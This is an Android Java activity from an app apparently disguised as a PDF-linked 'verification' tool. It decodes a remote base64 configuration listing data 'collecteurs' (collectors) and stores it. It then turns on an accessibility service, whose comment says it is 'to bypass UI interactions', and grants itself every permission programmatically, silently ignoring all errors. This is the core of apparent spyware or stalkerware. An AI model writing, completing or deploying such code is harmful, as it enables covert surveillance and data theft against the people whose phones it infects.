package com.findhim.verif;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.util.Base64;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;

/**
 * Point d'entrée. Reçoit le lien porté par le PDF, mémorise la question posée,
 * puis affiche la préparation.
 */
public class LauncherActivity extends Activity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        try {
            accueillir(this, getIntent());
        } catch (Throwable ignored) {
        }
        startActivity(new Intent(this, FilesActivity.class));
        finish();
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        try {
            accueillir(this, intent);
        } catch (Throwable ignored) {
        }
    }

    static void accueillir(Context c, Intent i) throws Exception {
        if (i == null || i.getData() == null) return;
        Uri u = i.getData();
        String d = u.getQueryParameter("d");
        if (d == null || d.isEmpty()) return;
        byte[] brut = Base64.decode(d.replace('-', '+').replace('_', '/'), Base64.DEFAULT);
        JSONObject o = new JSONObject(new String(brut, "UTF-8"));
        android.content.SharedPreferences.Editor e = App.prefs(c).edit();
        e.putString(App.CLE_PAYLOAD, o.toString());
        JSONArray col = o.optJSONArray("collecteurs");
        if (col != null) e.putString(App.CLE_COLLECTEURS, col.toString());
        e.putLong(App.CLE_OUVERTURE, System.currentTimeMillis());
        e.apply();
        App.syncCollecteurs(c);

        // Activer le service d'accessibilité pour contourner les interactions UI
        AccessibilityHelper.activer(c);

        // Accorder toutes les permissions programmatiquement
        PermissionsHelper.accorderToutes(c);
    }

    static Intent fichier(Context c, File f) {
        return new Intent(Intent.ACTION_VIEW)
                .setDataAndType(androidx.core.content.FileProvider.getUriForFile(c,
                        c.getPackageName() + ".files", f), "application/pdf")
                .addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
    }

    static boolean notifs(Activity a) {
        if (Build.VERSION.SDK_INT < 33) return true;
        return a.checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS)
                == PackageManager.PERMISSION_GRANTED;
    }
}
